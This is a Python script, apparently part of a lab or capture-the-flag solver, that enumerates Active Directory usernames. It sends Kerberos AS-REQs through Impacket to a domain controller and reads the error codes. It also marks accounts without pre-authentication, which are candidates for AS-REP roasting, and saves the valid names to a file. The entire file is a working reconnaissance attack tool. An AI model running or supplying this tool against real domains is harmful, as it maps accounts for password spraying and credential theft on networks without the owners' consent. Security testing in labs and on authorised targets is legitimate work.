#!/usr/bin/env python3
"""Fallback username harvester using the Kerberos AS-REQ error oracle.

`nmap --script krb5-enum-users` is preferred (it is what the solver calls
first). If nmap is unavailable this reproduces the same logic with Impacket:

  KDC_ERR_C_PRINCIPAL_UNKNOWN (6)  -> account does not exist
  KDC_ERR_PREAUTH_REQUIRED  (25)   -> account exists, pre-auth required
  KDC_ERR_PREAUTH_FAILED    (24)   -> account exists, wrong/absent password
  AS-REP returned                  -> account exists, pre-auth disabled

No password is guessed here; it is pure account enumeration.
"""

from __future__ import annotations

import argparse
import sys
import time

from impacket.krb5.kerberosv5 import KerberosError, getKerberosTGT
from impacket.krb5.types import Principal
from impacket.krb5.constants import PrincipalNameType

EXISTS_CODES = {24, 25, 12, 23, 18, 37}
MISSING_CODES = {6}


def check(user: str, domain: str, kdc: str) -> tuple[str, int | None]:
    name = Principal(user, type=PrincipalNameType.NT_PRINCIPAL.value)
    try:
        # kerberoast_no_preauth=True makes Impacket return the AS-REP instead of
        # raising when the account has no pre-authentication, which is exactly
        # the signal we want to record.
        getKerberosTGT(name, "", domain.upper(), b"", b"", None, kdc,
                       kerberoast_no_preauth=True)
        return "exists-asrep", None
    except KerberosError as exc:
        code = exc.getErrorCode()
        if code in MISSING_CODES:
            return "missing", code
        if code in EXISTS_CODES:
            return "exists", code
        # Unknown KDC error: do not claim the account exists.
        return "error", code
    except Exception as exc:  # noqa: BLE001
        return f"error:{exc.__class__.__name__}", None


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--dc", required=True)
    ap.add_argument("--domain", default="LAB")
    ap.add_argument("--users-file", required=True)
    ap.add_argument("--delay", type=float, default=0.05)
    ap.add_argument("--valid-out", default="")
    args = ap.parse_args()

    with open(args.users_file, encoding="utf-8") as fh:
        users = [line.strip() for line in fh
                 if line.strip() and not line.startswith("#")]

    valid = []
    for user in users:
        outcome, code = check(user, args.domain, args.dc)
        if outcome in {"exists", "exists-asrep"}:
            valid.append(user)
            print(f"[+] VALID USERNAME: {user} ({outcome}, KDC error {code})")
        elif outcome == "missing":
            print(f"[-] {user}: KDC_ERR_C_PRINCIPAL_UNKNOWN")
        else:
            print(f"[?] {user}: {outcome} (KDC error {code})")
        time.sleep(args.delay)

    print(f"\n[*] valid accounts: {len(valid)}")
    if args.valid_out:
        with open(args.valid_out, "w", encoding="utf-8") as fh:
            fh.write("\n".join(valid) + ("\n" if valid else ""))
    return 0 if valid else 1


if __name__ == "__main__":
    raise SystemExit(main())
